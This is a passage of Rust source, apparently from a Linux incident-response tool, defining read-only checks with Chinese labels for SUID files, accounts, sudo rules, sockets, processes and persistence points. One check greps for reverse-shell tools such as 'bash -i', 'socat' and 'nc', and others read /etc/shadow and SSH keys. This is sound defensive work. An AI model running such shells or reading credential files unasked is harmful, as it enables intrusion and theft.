        "command -v find >/dev/null 2>&1 || { echo 'find 不可用，本项未执行'; exit 0; }; find / -xdev -perm -4000 -type f 2>/dev/null | sort | head -n 300"
    )
    .flagging(command_findings::suid_program),
    portable!(
        "perm-sgid",
        Permissions,
        "SGID 可执行",
        "列出当前文件系统内带 SGID 位的文件。",
        "command -v find >/dev/null 2>&1 || { echo 'find 不可用，本项未执行'; exit 0; }; find / -xdev -perm -2000 -type f 2>/dev/null | sort | head -n 300"
    )
    .flagging(command_findings::sgid_program),
    portable!(
        "perm-world-writable",
        Permissions,
        "全局可写文件",
        "定位可能被任意用户修改的普通文件。",
        "command -v find >/dev/null 2>&1 || { echo 'find 不可用，本项未执行'; exit 0; }; find / -xdev -type f -perm -0002 -not -path '/proc/*' -not -path '/sys/*' 2>/dev/null | sort | head -n 300"
    )
    .flagging(command_findings::world_writable_file),
    portable!(
        "perm-capabilities",
        Permissions,
        "文件 Capabilities",
        "收集 Linux 文件能力集。",
        "command -v getcap >/dev/null 2>&1 && getcap -r / 2>/dev/null | head -n 300 || echo 'getcap not available'"
    )
    .flagging(command_findings::file_capability),
    portable!(
        "account-users",
        Accounts,
        "用户与登录 Shell",
        "列出用户名、UID、GID、主目录和 Shell。",
        "getent passwd | awk -F: '{print $1 \"\\t\" $3 \"\\t\" $4 \"\\t\" $6 \"\\t\" $7}' | sort"
    )
    .flagging(command_findings::login_account),
    portable!(
        "account-uid-zero",
        Accounts,
        "UID 0 账户",
        "检查所有拥有超级用户 UID 的账户。",
        "awk -F: '$3 == 0 {print $1 \"\\t\" $3 \"\\t\" $7}' /etc/passwd"
    )
    .flagging(command_findings::extra_root_account),
    portable!(
        "account-empty-password",
        Accounts,
        "空/锁定口令字段",
        "只读检查 shadow 中的空值和锁定标记；普通用户可能无权限。",
        "awk -F: '$2 == \"\" || $2 == \"!\" || $2 == \"*\" {print $1 \"\\t\" $2}' /etc/shadow 2>/dev/null | head -n 200"
    )
    .flagging(command_findings::empty_password),
    portable!(
        "account-sudoers",
        Accounts,
        "sudoers 有效配置",
        "收集非注释 sudoers 配置与片段目录。",
        "grep -vE '^[[:space:]]*(#|$)' /etc/sudoers 2>/dev/null; find /etc/sudoers.d -maxdepth 1 -type f -print 2>/dev/null | sort"
    )
    .flagging(command_findings::sudo_grant),
    portable!(
        "network-listen",
        Network,
        "监听端口",
        "列出 TCP/UDP 监听及其进程。",
        "ss -tulpen 2>/dev/null || netstat -tulpen 2>/dev/null || netstat -tuln 2>/dev/null || echo 'ss/netstat not available'"
    )
    .flagging(command_findings::suspicious_socket),
    portable!(
        "network-established",
        Network,
        "活动连接",
        "列出已建立 TCP 连接及关联进程。",
        "ss -tanp 2>/dev/null | head -n 500 || netstat -tanp 2>/dev/null | head -n 500 || netstat -tan 2>/dev/null | head -n 500"
    )
    .flagging(command_findings::suspicious_socket),
    portable!(
        "network-route",
        Network,
        "路由与策略",
        "收集路由表和策略路由。",
        "ip rule show 2>/dev/null; echo '--- routes ---'; ip route show table all 2>/dev/null || route -n 2>/dev/null"
    )
    .flagging(command_findings::policy_route),
    portable!(
        "network-firewall",
        Network,
        "防火墙规则",
        "只读收集 nftables、iptables 或 firewalld 规则。",
        "nft list ruleset 2>/dev/null || iptables-save 2>/dev/null || firewall-cmd --list-all-zones 2>/dev/null || echo 'firewall tooling not available'"
    )
    .flagging(command_findings::permissive_firewall),
    portable!(
        "process-cpu",
        Processes,
        "CPU 占用进程",
        "按 CPU 使用率列出前 100 个进程。",
        "ps -eo pid,ppid,user,stat,pcpu,pmem,lstart,args --sort=-pcpu 2>/dev/null | head -n 101"
    )
    .flagging(command_findings::suspicious_process),
    portable!(
        "process-memory",
        Processes,
        "内存占用进程",
        "按内存使用率列出前 100 个进程。",
        "ps -eo pid,ppid,user,stat,pcpu,pmem,rss,vsz,args --sort=-pmem 2>/dev/null | head -n 101"
    )
    .flagging(command_findings::suspicious_process),
    portable!(
        "process-deleted",
        Processes,
        "已删除文件与映射",
        "查看进程仍持有的已删除文件和映射；升级、日志轮转也可能产生此现象。",
        DELETED_PROCESS_FILES
    )
    .self_checked()
    .with_timeout(60)
    .flagging(command_findings::collection_finding),
    portable!(
        "process-tree",
        Processes,
        "进程树",
        "展示进程父子关系与完整命令行。",
        "ps -eo pid,ppid,user,stat,lstart,args --forest 2>/dev/null | head -n 500"
    )
    .flagging(command_findings::suspicious_process),
    CommandDefinition::adapted(
        "persistence-services",
        CommandCategory::Persistence,
        "已启用服务",
        "按当前系统服务管理器列出启动项。",
        FamilyCommands {
            default: "systemctl list-unit-files --type=service --no-pager 2>/dev/null || service --status-all 2>/dev/null || find /etc/init.d -maxdepth 1 -type f -print 2>/dev/null",
            debian: Some(
                "systemctl list-unit-files --type=service --no-pager 2>/dev/null || service --status-all 2>/dev/null",
            ),
            redhat: Some(
                "systemctl list-unit-files --type=service --no-pager 2>/dev/null || chkconfig --list 2>/dev/null",
            ),
            alpine: Some(
                "rc-status -a 2>/dev/null || find /etc/init.d -maxdepth 1 -type f -print 2>/dev/null",
            ),
        },
    )
    .flagging(command_findings::service_anomaly),
    portable!(
        "persistence-cron",
        Persistence,
        "计划任务",
        "汇总系统 cron、anacron 与用户 crontab 文件。",
        "command -v find >/dev/null 2>&1 || { echo 'find 不可用，本项未执行'; exit 0; }; find /etc/cron.d /etc/cron.daily /etc/cron.hourly /etc/cron.weekly /etc/cron.monthly /var/spool/cron -maxdepth 2 -type f -print 2>/dev/null | sort | head -n 500"
    )
    .flagging(command_findings::remote_execution_hint),
    portable!(
        "persistence-timers",
        Persistence,
        "systemd Timers",
        "列出所有 systemd timer。",
        "systemctl list-timers --all --no-pager 2>/dev/null || echo 'systemd timers not available'"
    )
    .flagging(command_findings::compromise_marker),
    portable!(
        "persistence-shell",
        Persistence,
        "Shell 启动脚本",
        "列出全局及用户 Shell 启动脚本元数据。",
        "command -v find >/dev/null 2>&1 || { echo 'find 不可用，本项未执行'; exit 0; }; find /etc/profile /etc/profile.d /etc/bashrc /etc/bash.bashrc /root /home -maxdepth 3 -type f \\( -name '.bashrc' -o -name '.profile' -o -name '*.sh' \\) -exec ls -ld -- {} + 2>/dev/null | head -n 500"
    )
    .flagging(command_findings::remote_execution_hint),
    portable!(
        "log-auth",
        Logs,
        "认证日志",
        "收集最近认证成功、失败和 sudo 线索。",
        "lr=$(journalctl -n 500 --no-pager -u ssh -u sshd -t sudo 2>/dev/null); case \"$lr\" in ''|*'No entries'*|*'no entries'*) tail -n 500 /var/log/auth.log /var/log/secure 2>/dev/null;; *) printf '%s\\n' \"$lr\";; esac"
    )
    .flagging(command_findings::authentication_alert),
    portable!(
        "log-errors",
        Logs,
        "系统错误",
        "收集本次启动的 error 级别日志。",
        "lr=$(journalctl -b -p err..alert -n 500 --no-pager 2>/dev/null); case \"$lr\" in ''|*'No entries'*|*'no entries'*) tail -n 500 /var/log/messages /var/log/syslog 2>/dev/null;; *) printf '%s\\n' \"$lr\";; esac"
    )
    .flagging(command_findings::system_alert),
    portable!(
        "log-kernel",
        Logs,
        "内核日志",
        "收集最近内核告警和驱动异常。",
        "lr=$(journalctl -k -n 500 --no-pager 2>/dev/null); case \"$lr\" in ''|*'No entries'*|*'no entries'*) dmesg 2>/dev/null | tail -n 500;; *) printf '%s\\n' \"$lr\";; esac"
    )
    .flagging(command_findings::system_alert),
    portable!(
        "file-recent-executable",
        Files,
        "近期可执行文件",
        "定位最近七天修改且带执行位的文件。",
        "command -v find >/dev/null 2>&1 || { echo 'find 不可用，本项未执行'; exit 0; }; find /tmp /var/tmp /dev/shm /usr/local/bin /opt -xdev -type f -mtime -7 -perm /111 -exec ls -ld -- {} + 2>/dev/null | head -n 500"
    )
    .flagging(command_findings::any_hit),
    portable!(
        "file-hidden",
        Files,
        "隐藏文件",
        "列出常见可写位置下的隐藏普通文件。",
        "command -v find >/dev/null 2>&1 || { echo 'find 不可用，本项未执行'; exit 0; }; find /tmp /var/tmp /dev/shm /home /root -xdev \\( -type f -o -type d \\) -name '.*' -not -name '.' -not -name '..' -exec ls -ld -- {} + 2>/dev/null | head -n 500"
    )
    .flagging(command_findings::planted_file),
    portable!(
        "file-largest",
        Files,
        "大文件",
        "列出当前文件系统内最大的 100 个普通文件。",
        "command -v find >/dev/null 2>&1 || { echo 'find 不可用，本项未执行'; exit 0; }; find / -xdev -type f -size +10M -exec du -b {} + 2>/dev/null | sort -nr | head -n 100"
    )
    .flagging(command_findings::compromise_marker),
    portable!(
        "container-running",
        Containers,
        "运行中容器",
        "只读列出 Docker 或 Podman 容器。",
        "docker ps --no-trunc 2>/dev/null || podman ps --no-trunc 2>/dev/null || echo 'docker/podman not available'"
    )
    .flagging(command_findings::container_workload),
    portable!(
        "container-images",
        Containers,
        "容器镜像",
        "只读列出本地镜像及摘要。",
        "docker images --digests --no-trunc 2>/dev/null || podman images --digests --no-trunc 2>/dev/null || echo 'docker/podman not available'"
    )
    .flagging(command_findings::dangling_image),
    portable!(
        "system-kernel",
        System,
        "系统与内核",
        "收集发行版、内核、架构和运行时间。",
        "cat /etc/os-release 2>/dev/null; echo '---'; uname -a; echo '---'; uptime"
    )
    .flagging(command_findings::compromise_marker),
    portable!(
        "system-resources",
        System,
        "资源使用",
        "收集 CPU、内存、文件系统和 inode 概览。",
        "nproc 2>/dev/null; free -h 2>/dev/null; echo '--- filesystems ---'; df -hT 2>/dev/null; echo '--- inodes ---'; df -hi 2>/dev/null"
    )
    .flagging(command_findings::high_utilisation),
    portable!(
        "system-mounts",
        System,
        "挂载与命名空间",
        "列出挂载点、文件系统和选项。",
        "findmnt -o TARGET,SOURCE,FSTYPE,OPTIONS 2>/dev/null || mount 2>/dev/null"
    )
    .flagging(command_findings::insecure_mount),
    portable!(
        "system-modules",
        System,
        "内核模块",
        "列出已加载内核模块及签名状态线索。",
        "lsmod 2>/dev/null; echo '--- taint ---'; cat /proc/sys/kernel/tainted 2>/dev/null"
    )
    .flagging(command_findings::tainted_kernel),
    portable!(
        "perm-world-writable-dir",
        Permissions,
        "全局可写目录",
        "定位任意用户都能写入的目录，重点看缺少粘滞位的位置。",
        "command -v find >/dev/null 2>&1 || { echo 'find 不可用，本项未执行'; exit 0; }; find / -xdev -type d -perm -0002 -not -path '/proc/*' -not -path '/sys/*' -exec ls -ld -- {} + 2>/dev/null | head -n 300"
    )
    .with_timeout(60)
    .flagging(command_findings::world_writable_directory),
    portable!(
        "perm-no-owner",
        Permissions,
        "无属主文件",
        "查找已删除账号遗留或异常创建的文件。",
        "command -v find >/dev/null 2>&1 || { echo 'find 不可用，本项未执行'; exit 0; }; find / -xdev \\( -nouser -o -nogroup \\) -exec ls -ld -- {} + 2>/dev/null | head -n 300"
    )
    .with_timeout(60)
    .flagging(command_findings::unowned_path),
    portable!(
        "perm-key-files",
        Permissions,
        "关键文件权限",
        "检查账号、认证和 SSH 配置文件的属主与权限。",
        "ls -l /etc/passwd /etc/shadow /etc/group /etc/gshadow /etc/sudoers /etc/ssh/sshd_config /etc/crontab 2>/dev/null"
    )
    .flagging(command_findings::account_file_mode),
    portable!(
        "perm-path-writable",
        Permissions,
        "PATH 中的可写目录",
        "查找搜索路径里可被普通用户写入的目录，这类目录容易被投放同名程序。",
        "printf '%s\\n' \"$PATH\" | tr ':' '\\n' | while read -r dir; do [ -n \"$dir\" ] && [ -d \"$dir\" ] && [ -w \"$dir\" ] && ls -ld \"$dir\"; done 2>/dev/null"
    )
    .flagging(command_findings::shared_writable_directory),
    portable!(
        "perm-acl",
        Permissions,
        "扩展 ACL 授权",
        "列出在标准权限之外额外授权的文件。",
        "command -v getfacl >/dev/null 2>&1 && find /etc /root /home /var/www -maxdepth 3 -exec getfacl -s {} + 2>/dev/null | head -n 300 || echo 'getfacl 不可用'"
    )
    .with_timeout(60)
    .flagging(command_findings::acl_grant),
    portable!(
        "perm-immutable",
        Permissions,
        "受保护属性文件",
        "查找被加上不可修改或只可追加属性的文件，攻击者常用它锁住后门。",
        "command -v lsattr >/dev/null 2>&1 && lsattr -Ra /etc /root /var/spool/cron 2>/dev/null | awk 'NF==2 && substr($2,1,1)==\"/\" && $1 ~ /^[-a-zA-Z]+$/ && $1 ~ /[ai]/ {print}' | head -n 200 || echo 'lsattr 不可用'"
    )
    .with_timeout(60)
    .flagging(command_findings::locked_attribute),
    portable!(
        "perm-sudo-nopasswd",
        Permissions,
        "免密提权规则",
        "找出无需口令即可提权的 sudo 配置。",
        "grep -rnE 'NOPASSWD|!authenticate' /etc/sudoers /etc/sudoers.d 2>/dev/null | head -n 200"
    )
    .flagging(command_findings::passwordless_sudo),
    portable!(
        "perm-ssh-key-files",
        Permissions,
        "SSH 密钥文件",
        "列出各账号下的授权公钥与私钥文件位置和权限。",
        "ls -la /root/.ssh 2>/dev/null; echo '--- 用户密钥 ---'; find /home -maxdepth 3 -name 'authorized_keys*' -o -maxdepth 3 -name 'id_*' -exec ls -ld -- {} + 2>/dev/null | head -n 200"
    )
    .flagging(command_findings::ssh_key_exposure),
    portable!(
        "account-logged-in",
        Accounts,
        "当前登录会话",
        "查看此刻在线的账号、来源地址和正在执行的命令。",
        "w 2>/dev/null || who -a 2>/dev/null || echo 'w/who 不可用'"
    )
    .flagging(command_findings::remote_session),
    portable!(
        "account-last-login",
        Accounts,
        "最近登录记录",
        "按时间倒序列出最近的登录来源。",
        "last -n 200 -a 2>/dev/null | head -n 200 || echo 'last 不可用'"
    )
    .flagging(command_findings::remote_session),
    portable!(
        "account-failed-login",
        Accounts,
        "登录失败记录",
        "列出失败的登录尝试，用于判断是否存在爆破。",
        "lastb -n 200 2>/dev/null | head -n 200 || echo 'lastb 不可用或权限不足'"
    )
    .flagging(command_findings::any_hit),
    portable!(
        "account-groups",
        Accounts,
        "用户组清单",
        "列出全部用户组及其成员。",
        "getent group | sort"
    )
    .flagging(command_findings::privileged_group_listing),
    portable!(
        "account-privileged-groups",
        Accounts,
        "特权组成员",
        "检查 root、sudo、docker 等高权限组里多出来的成员。",
        "for g in root wheel sudo admin adm docker lxd disk shadow systemd-journal; do getent group \"$g\" 2>/dev/null; done"
    )
    .flagging(command_findings::privileged_group_member),
    portable!(
        "account-login-shells",
        Accounts,
        "可登录账号",
        "筛选出拥有可交互登录 Shell 的账号。",
        "getent passwd | awk -F: '$7 !~ /nologin|false|halt|sync/ {print $1 \"\\t\" $3 \"\\t\" $7}'"
    )
    .flagging(command_findings::login_account),
    portable!(
        "account-file-changes",
        Accounts,
        "账号文件变更时间",
        "查看账号相关文件的最后修改时间，判断是否被新增或改写。",
        "stat -c '%n mtime=%y uid=%U mode=%a' /etc/passwd /etc/shadow /etc/group /etc/gshadow /etc/sudoers 2>/dev/null || ls -l /etc/passwd /etc/shadow /etc/group /etc/sudoers 2>/dev/null; echo '--- 备份文件 ---'; ls -l /etc/passwd- /etc/shadow- /etc/group- 2>/dev/null"
    )
    .flagging(command_findings::account_file_exposure),
    portable!(
        "account-authorized-keys",
        Accounts,
        "SSH 授权公钥内容",
        "汇总各账号 authorized_keys 里的公钥，核对是否有陌生密钥。",
        "command -v find >/dev/null 2>&1 || { echo 'find 不可用，本项未执行'; exit 0; }; find /root /home -maxdepth 4 -name authorized_keys 2>/dev/null | while read -r f; do echo \"--- $f ---\"; cat \"$f\" 2>/dev/null; done | head -n 300"
    )
    .flagging(command_findings::authorized_key),
    portable!(
        "account-sshd-config",
        Accounts,
        "SSH 服务配置",
        "展开 SSH 服务的生效配置，关注 root 登录与认证方式。",
        "sshd -T 2>/dev/null | head -n 200 || grep -vE '^[[:space:]]*(#|$)' /etc/ssh/sshd_config 2>/dev/null | head -n 200"
    )
    .flagging(command_findings::risky_ssh_setting),
    portable!(
        "account-password-policy",
        Accounts,
        "口令策略",
        "收集口令长度、有效期与认证模块配置。",
        "grep -vE '^[[:space:]]*(#|$)' /etc/login.defs 2>/dev/null | head -n 80; echo '--- 认证模块 ---'; grep -rnE 'pam_(unix|pwquality|cracklib|faillock|tally)' /etc/pam.d 2>/dev/null | head -n 100"
    )
    .flagging(command_findings::weak_password_policy),
    portable!(
        "account-expiry",
        Accounts,
        "口令与账号有效期",
        "读取每个账号的口令最后修改时间与到期设置。",
        "awk -F: '{s=\"set\"; if ($2 == \"\") s=\"empty\"; else if ($2 ~ /^[!*]/) s=\"locked\"; printf \"%s state=%s last=%s min=%s max=%s warn=%s inactive=%s expire=%s\\n\", $1, s, $3, $4, $5, $6, $7, $8}' /etc/shadow 2>/dev/null | head -n 200 || echo '需要更高权限'"
    )
    .flagging(command_findings::password_never_set),
    portable!(
        "account-source",
        Accounts,
        "账号来源配置",
        "确认账号是否来自域控、LDAP 等外部目录服务。",
        "grep -vE '^[[:space:]]*(#|$)' /etc/nsswitch.conf 2>/dev/null; echo '--- 目录服务 ---'; ls -l /etc/sssd /etc/ldap /etc/openldap 2>/dev/null"
    )
    .flagging(command_findings::external_account_source),
    portable!(
        "account-privilege-history",
        Accounts,
        "提权命令记录",
        "从认证日志里提取 sudo 与切换用户的记录。",
        "grep -hE 'sudo:|su\\[|COMMAND=' /var/log/auth.log /var/log/secure 2>/dev/null | tail -n 300 || journalctl -t sudo -n 300 --no-pager 2>/dev/null"
    )
    .flagging(command_findings::privilege_command_record),
    portable!(
        "network-interfaces",
        Network,
        "网卡与地址",
        "列出全部网卡、IP 地址和状态。",
        "ip -o addr show 2>/dev/null; echo '--- 链路 ---'; ip -o link show 2>/dev/null || ifconfig -a 2>/dev/null || echo 'ip/ifconfig 不可用'"
    )
    .flagging(command_findings::promiscuous_link),
    portable!(
        "network-arp",
        Network,
        "ARP 邻居表",
        "查看同网段通信过的主机。",
        "ip neigh show 2>/dev/null || arp -an 2>/dev/null || cat /proc/net/arp 2>/dev/null"
    )
    .flagging(command_findings::static_arp),
    portable!(
        "network-dns",
        Network,
        "域名解析配置",
        "检查 DNS 服务器与 hosts 文件是否被篡改。",
        "cat /etc/resolv.conf 2>/dev/null; echo '--- hosts ---'; cat /etc/hosts 2>/dev/null; echo '--- 解析顺序 ---'; grep '^hosts' /etc/nsswitch.conf 2>/dev/null"
    )
    .flagging(command_findings::host_override),
    portable!(
        "network-socket-summary",
        Network,
        "连接数统计",
        "汇总各状态的连接数量，快速判断异常外联规模。",
        "ss -s 2>/dev/null || netstat -s 2>/dev/null | head -n 100 || echo 'ss/netstat 不可用'"
    )
    .flagging(command_findings::high_connection_count),
    portable!(
        "network-outbound",
        Network,
        "对外已建立连接",
        "只看非本机回环的已建立连接，用于发现反连和外传。",
        "ss -tanp state established 2>/dev/null | grep -vE '127\\.0\\.0\\.1|::1' | head -n 300 || netstat -anp 2>/dev/null | grep ESTABLISHED | head -n 300"
    )
    .flagging(command_findings::suspicious_socket),
    portable!(
        "network-top-remote",
        Network,
        "远端地址排名",
        "按连接数排列对端地址，定位集中通信的目标。",
        "ss -tan 2>/dev/null | awk 'NR>1 {print $5}' | sed 's/:[0-9]*$//' | sort | uniq -c | sort -nr | head -n 50"
    )
    .flagging(command_findings::frequent_source),
    portable!(
        "network-promisc",
        Network,
        "混杂模式网卡",
        "检查是否有网卡被置于抓包模式。",
        "ip -o link show 2>/dev/null | grep -i promisc; echo '--- 全部链路 ---'; ip -o link show 2>/dev/null | head -n 50"
    )
    .flagging(command_findings::promiscuous_link),
    portable!(
        "network-process-map",
        Network,
        "端口与进程对应",
        "把监听端口和外联连接映射到具体进程。",
        "command -v lsof >/dev/null 2>&1 && lsof -nPi 2>/dev/null | head -n 300 || ss -tulpna 2>/dev/null | head -n 300"
    )
    .with_timeout(60)
    .flagging(command_findings::suspicious_socket),
    portable!(
        "network-nat",
        Network,
        "转发与地址转换规则",
        "查看 NAT 表和转发链，判断是否被配置成跳板。",
        "iptables -t nat -L -n -v 2>/dev/null | head -n 200; echo '--- 转发链 ---'; iptables -L FORWARD -n -v 2>/dev/null | head -n 100 || echo 'iptables 不可用'"
    )
    .flagging(command_findings::traffic_redirection),
    portable!(
        "network-kernel-params",
        Network,
        "网络内核参数",
        "检查转发、重定向、源路由等与攻击面相关的开关。",
        "sysctl -a 2>/dev/null | grep -E 'ip_forward|rp_filter|accept_redirects|send_redirects|accept_source_route|syncookies' | head -n 60 || echo 'sysctl 不可用'"
    )
    .flagging(command_findings::risky_network_parameter),
    portable!(
        "network-namespaces",
        Network,
        "网络命名空间与网桥",
        "列出隔离的网络空间和网桥，容器环境常见。",
        "ip netns list 2>/dev/null; echo '--- 网桥 ---'; bridge link show 2>/dev/null; ls -l /var/run/netns 2>/dev/null"
    )
    .flagging(command_findings::compromise_marker),
    portable!(
        "network-proxy",
        Network,
        "代理配置",
        "查找系统与全局配置里设置的出网代理。",
        "env 2>/dev/null | grep -iE 'proxy'; echo '--- 全局配置 ---'; grep -rniE 'http_proxy|https_proxy|all_proxy' /etc/environment /etc/profile /etc/profile.d 2>/dev/null | head -n 50"
    )
    .flagging(command_findings::proxy_setting),
    portable!(
        "network-listen-summary",
        Network,
        "监听端口汇总",
        "按端口去重列出监听服务，便于和资产清单核对。",
        "ss -tulnp 2>/dev/null | awk 'NR>1 {print $1, $5, $7}' | sort -u | head -n 200 || netstat -tuln 2>/dev/null | head -n 200"
    )
    .flagging(command_findings::suspicious_socket),
    portable!(
        "process-all",
        Processes,
        "全量进程清单",
        "列出所有进程及完整命令行。",
        "ps -ef 2>/dev/null | head -n 500 || ps aux 2>/dev/null | head -n 500"
    )
    .flagging(command_findings::suspicious_process),
    portable!(
        "process-hidden",
        Processes,
        "隐藏进程比对",
        "比对 /proc 与进程列表，发现被工具隐藏的进程。",
        "for p in /proc/[0-9]*; do pid=${p#/proc/}; ps -p \"$pid\" >/dev/null 2>&1 || echo \"仅存在于 /proc 的进程: $pid $(cat \"$p/comm\" 2>/dev/null)\"; done 2>/dev/null | head -n 100"
    )
    .with_timeout(60)
    .flagging(command_findings::any_hit),
    portable!(
        "process-root-notty",
        Processes,
        "无终端的 root 进程",
        "筛选脱离终端运行的高权限进程。",
        "ps -eo pid,ppid,user,tty,stat,lstart,args 2>/dev/null | awk 'NR==1 || ($3==\"root\" && $4==\"?\")' | head -n 300"
    )
    .flagging(command_findings::suspicious_process),
    portable!(
        "process-recent",
        Processes,
        "最近启动的进程",
        "按运行时长升序排列，最新拉起的进程排在前面。",
        "ps -eo pid,ppid,user,etimes,lstart,args --sort=etimes 2>/dev/null | head -n 100 || ps -eo pid,ppid,user,lstart,args 2>/dev/null | head -n 100"
    )
    .flagging(command_findings::suspicious_process),
    portable!(
        "process-reparented",
        Processes,
        "被 init 收养的进程",
        "父进程为 1 的进程常见于脱离会话的后门。",
        "ps -eo pid,ppid,user,stat,etimes,args 2>/dev/null | awk 'NR==1 || $2==1' | head -n 300"
    )
    .flagging(command_findings::suspicious_process),
    portable!(
        "process-preload",
        Processes,
        "预加载与会话环境",
        "关联预加载线索、父进程、会话与文件映射；核对采集前后的进程身份，环境只显示变量名。",
        PROCESS_PRELOAD
    )
    .self_checked()
    .with_timeout(60)
    .flagging(command_findings::collection_finding),
    portable!(
        "process-exe-path",
        Processes,
        "可疑映像路径",
        "找出可执行文件位于临时目录或已被删除的进程。",
        "ls -l /proc/[0-9]*/exe 2>/dev/null | grep -E 'deleted|/tmp/|/dev/shm|/var/tmp' | head -n 200"
    )
    .flagging(command_findings::any_hit),
    portable!(
        "process-interpreters",
        Processes,
        "解释器与工具进程",
        "列出脚本解释器和常见网络工具进程。",
        "ps -eo pid,ppid,user,args 2>/dev/null | grep -E '(python|perl|php|ruby|node|socat|ncat|nc -|bash -i|sh -i)' | grep -v grep | head -n 200"
    )
    .flagging(command_findings::suspicious_process),
    portable!(
        "process-threads",
        Processes,
        "线程数排行",
        "线程数异常的进程往往在做批量任务。",
        "ps -eo pid,user,nlwp,args --sort=-nlwp 2>/dev/null | head -n 50"
    )
    .flagging(command_findings::suspicious_process),
    portable!(
        "process-blocked",
        Processes,
        "阻塞状态进程",
        "列出处于不可中断状态的进程，多与磁盘或网络异常相关。",
        "ps -eo pid,ppid,stat,wchan,args 2>/dev/null | awk 'NR==1 || $3 ~ /^D/' | head -n 100"
    )
    .flagging(command_findings::any_hit),
    portable!(
        "process-open-files",
        Processes,
        "进程打开的文件",
        "查看进程持有的文件与工作目录。",
        "command -v lsof >/dev/null 2>&1 && lsof -n 2>/dev/null | head -n 500 || ls -l /proc/[0-9]*/cwd 2>/dev/null | head -n 300"
    )
    .with_timeout(60)
    .flagging(command_findings::suspicious_process),
    portable!(
        "process-cgroup",
        Processes,
        "进程归属关系",
        "按服务和容器分组查看进程归属。",
        "systemd-cgls --no-pager 2>/dev/null | head -n 200 || cat /proc/1/cgroup 2>/dev/null"
    )
    .flagging(command_findings::compromise_marker),
    portable!(
        "process-high-cpu",
        Processes,
        "持续高占用进程",
        "筛选 CPU 占用超过一半的进程，挖矿类程序特征明显。",
        "ps -eo pid,ppid,user,pcpu,pmem,etimes,args --sort=-pcpu 2>/dev/null | awk 'NR==1 || $4 > 50' | head -n 50"
    )
    .flagging(command_findings::suspicious_process),
    portable!(
        "persistence-user-crontab",
        Persistence,
        "用户计划任务内容",
        "读取每个账号的 crontab 内容。",
        "for f in /var/spool/cron/crontabs/* /var/spool/cron/*; do [ -f \"$f\" ] && { echo \"--- $f ---\"; cat \"$f\" 2>/dev/null; }; done 2>/dev/null | head -n 300"
    )
    .flagging(command_findings::remote_execution_hint),
    portable!(
        "persistence-system-crontab",
        Persistence,
        "系统计划任务内容",
        "读取 /etc/crontab 与 cron.d 下的任务内容。",
        "cat /etc/crontab 2>/dev/null; for f in /etc/cron.d/*; do [ -f \"$f\" ] && { echo \"--- $f ---\"; cat \"$f\" 2>/dev/null; }; done 2>/dev/null | head -n 300"
    )
    .flagging(command_findings::remote_execution_hint),
    portable!(
        "persistence-at",
        Persistence,
        "一次性定时任务",
        "查看 at 队列中的待执行任务。",
        "atq 2>/dev/null; ls -l /var/spool/at /var/spool/cron/atjobs 2>/dev/null | head -n 100"
    )
    .flagging(command_findings::any_hit),
    portable!(
        "persistence-recent-units",
        Persistence,
        "近期改动的服务单元",
        "列出最近三十天被创建或修改的服务文件。",
        "command -v find >/dev/null 2>&1 || { echo 'find 不可用，本项未执行'; exit 0; }; find /etc/systemd /lib/systemd /usr/lib/systemd -name '*.service' -mtime -30 -exec ls -ld -- {} + 2>/dev/null | head -n 200"
    )
    .with_timeout(60)
    .flagging(command_findings::any_hit),
    portable!(
        "persistence-user-units",
        Persistence,
        "用户级服务单元",
        "检查用户目录下的自启服务。",
        "command -v find >/dev/null 2>&1 || { echo 'find 不可用，本项未执行'; exit 0; }; find /home /root -maxdepth 5 -path '*/.config/systemd/*' -type f -exec ls -ld -- {} + 2>/dev/null | head -n 200; echo '--- 用户单元 ---'; systemctl --user list-unit-files --no-pager 2>/dev/null | head -n 100"
    )
    .with_timeout(60)
    .flagging(command_findings::any_hit),
    portable!(
        "persistence-rc",
        Persistence,
        "开机脚本与运行级",
        "查看 rc.local 与各运行级下的启动脚本。",
        "cat /etc/rc.local 2>/dev/null; echo '--- init 脚本 ---'; ls -l /etc/init.d 2>/dev/null | head -n 100; echo '--- 运行级目录 ---'; ls -l /etc/rc*.d 2>/dev/null | head -n 200"
    )
    .flagging(command_findings::remote_execution_hint),
    portable!(
        "persistence-ldso",
        Persistence,
        "动态链接配置",
        "检查预加载与库搜索路径是否被插入异常条目。",
        "cat /etc/ld.so.preload 2>/dev/null; echo '--- 搜索路径 ---'; cat /etc/ld.so.conf 2>/dev/null; ls -l /etc/ld.so.conf.d 2>/dev/null; cat /etc/ld.so.conf.d/*.conf 2>/dev/null | head -n 100"
    )
    .flagging(command_findings::remote_execution_hint),
    portable!(
        "persistence-profile-content",
        Persistence,
        "全局登录脚本内容",
        "读取全局 Shell 启动脚本，定位注入的命令。",
        "for f in /etc/profile /etc/bash.bashrc /etc/bashrc /etc/profile.d/*; do [ -f \"$f\" ] && { echo \"--- $f ---\"; cat \"$f\" 2>/dev/null; }; done 2>/dev/null | head -n 400"
    )
    .flagging(command_findings::remote_execution_hint),
    portable!(
        "persistence-user-rc",
        Persistence,
        "用户登录脚本内容",
        "读取各账号的 Shell 启动脚本。",
        "for f in /root/.bashrc /root/.bash_profile /root/.profile /home/*/.bashrc /home/*/.bash_profile /home/*/.profile; do [ -f \"$f\" ] && { echo \"--- $f ---\"; cat \"$f\" 2>/dev/null; }; done 2>/dev/null | head -n 400"
    )
    .flagging(command_findings::remote_execution_hint),
    portable!(
        "persistence-motd",
        Persistence,
        "登录横幅脚本",
        "登录时自动执行的横幅脚本也可被用作后门。",
        "ls -l /etc/update-motd.d /etc/motd /etc/issue /etc/issue.net 2>/dev/null; echo '--- 脚本内容 ---'; cat /etc/update-motd.d/* 2>/dev/null | head -n 200"
    )
    .flagging(command_findings::remote_execution_hint),
    portable!(
        "persistence-udev",
        Persistence,
        "设备触发规则",
        "检查设备事件触发执行的规则。",
        "command -v find >/dev/null 2>&1 || { echo 'find 不可用，本项未执行'; exit 0; }; find /etc/udev/rules.d /lib/udev/rules.d -type f -mtime -90 -exec ls -ld -- {} + 2>/dev/null | head -n 100; echo '--- 带执行动作 ---'; grep -rlE 'RUN\\+?=' /etc/udev/rules.d 2>/dev/null | head -n 50"
    )
    .flagging(command_findings::remote_execution_hint),
    portable!(
        "persistence-modules",
        Persistence,
        "开机加载的内核模块",
        "查看随系统启动自动加载的模块配置。",
        "cat /etc/modules 2>/dev/null; ls -l /etc/modules-load.d /etc/modprobe.d 2>/dev/null; cat /etc/modules-load.d/*.conf /etc/modprobe.d/*.conf 2>/dev/null | head -n 200"
    )
    .flagging(command_findings::remote_execution_hint),
    portable!(
        "persistence-inetd",
        Persistence,
        "超级守护进程服务",
        "检查 inetd 与 xinetd 中注册的服务。",
